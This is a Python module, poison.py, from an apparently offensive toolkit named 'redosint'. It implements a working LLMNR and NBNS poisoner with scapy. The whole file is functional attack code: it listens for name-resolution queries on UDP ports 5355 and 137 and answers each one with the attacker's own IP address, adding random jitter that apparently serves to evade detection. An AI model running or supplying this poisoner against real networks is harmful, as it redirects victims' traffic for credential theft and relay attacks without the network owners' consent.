# Archivo: poison.py
# Ruta: redosint/modules/poison.py
import logging
import threading

from scapy.all import AsyncSniffer, Ether, IP, UDP
from scapy.layers.dns import DNSRR
from scapy.layers.llmnr import LLMNRQuery, LLMNRResponse
from scapy.layers.netbios import (NBNSHeader, NBNSQueryRequest,
                                  NBNSQueryResponse, NBNS_ADD_ENTRY)

from .. import netguard
from ..util import iface_ipv4, iface_mac, jitter

log = logging.getLogger("redosint.poison")


def _build_llmnr(pkt, me_ip, my_mac):
    q = pkt[LLMNRQuery]
    if not q.qd:
        return None
    qname = q.qd.qname
    resp = LLMNRResponse(id=q.id, qd=q.qd,
                         an=DNSRR(rrname=qname, type="A", ttl=30, rdata=me_ip))
    return (Ether(src=my_mac, dst=pkt[Ether].src) /
            IP(src=me_ip, dst=pkt[IP].src) /
            UDP(sport=5355, dport=pkt[UDP].sport) /
            resp)


def _build_nbns(pkt, me_ip, my_mac):
    h = pkt[NBNSHeader]
    q = pkt[NBNSQueryRequest]
    resp = (NBNSHeader(NAME_TRN_ID=h.NAME_TRN_ID, RESPONSE=1, OPCODE=0, NM_FLAGS=0x50,
                       QDCOUNT=0, ANCOUNT=1, NSCOUNT=0, ARCOUNT=0) /
            NBNSQueryResponse(RR_NAME=q.QUESTION_NAME, SUFFIX=q.SUFFIX, NULL=0,
                              QUESTION_TYPE=0x20, QUESTION_CLASS=1, TTL=165,
                              ADDR_ENTRY=[NBNS_ADD_ENTRY(NB_ADDRESS=me_ip)]))
    return (Ether(src=my_mac, dst=pkt[Ether].src) /
            IP(src=me_ip, dst=pkt[IP].src) /
            UDP(sport=137, dport=pkt[UDP].sport) /
            resp)


def start(cfg, stop, sink=None):
    me_ip = iface_ipv4(cfg.iface)
    if not me_ip:
        print(f"[poison] {cfg.iface} sin IPv4, se omite")
        return None
    my_mac = iface_mac(cfg.iface)
    if not my_mac:
        print(f"[poison] no se pudo leer la MAC de {cfg.iface}, se omite")
        return None

    sent = {"llmnr": 0, "nbns": 0}

    def handle(pkt):
        if sink is not None:
            sink.write(pkt)
        try:
            if not pkt.haslayer(Ether) or not pkt.haslayer(IP) or not pkt.haslayer(UDP):
                return
            if pkt.haslayer(LLMNRQuery) and pkt[LLMNRQuery].qr == 0 and pkt[UDP].dport == 5355:
                jitter(0.01, 0.06)
                r = _build_llmnr(pkt, me_ip, my_mac)
                if r is not None:
                    netguard.tx(r, iface=cfg.iface, profile=cfg.profile)
                    sent["llmnr"] += 1
            elif pkt.haslayer(NBNSQueryRequest) and pkt[UDP].dport == 137:
                jitter(0.01, 0.06)
                netguard.tx(_build_nbns(pkt, me_ip, my_mac), iface=cfg.iface, profile=cfg.profile)
                sent["nbns"] += 1
        except Exception:
            log.debug("respuesta de poison fallida", exc_info=True)

    sniffer = AsyncSniffer(iface=cfg.iface, prn=handle, store=0,
                           filter="udp port 5355 or udp port 137")
    sniffer.start()

    def _report():
        while not stop["v"]:
            threading.Event().wait(30)
        log.info("poison enviado: llmnr=%s nbns=%s", sent["llmnr"], sent["nbns"])

    threading.Thread(target=_report, daemon=True).start()
    print(f"[poison] LLMNR/NBNS activo, IPv4 senuelo {me_ip} ({my_mac})")
    return sniffer
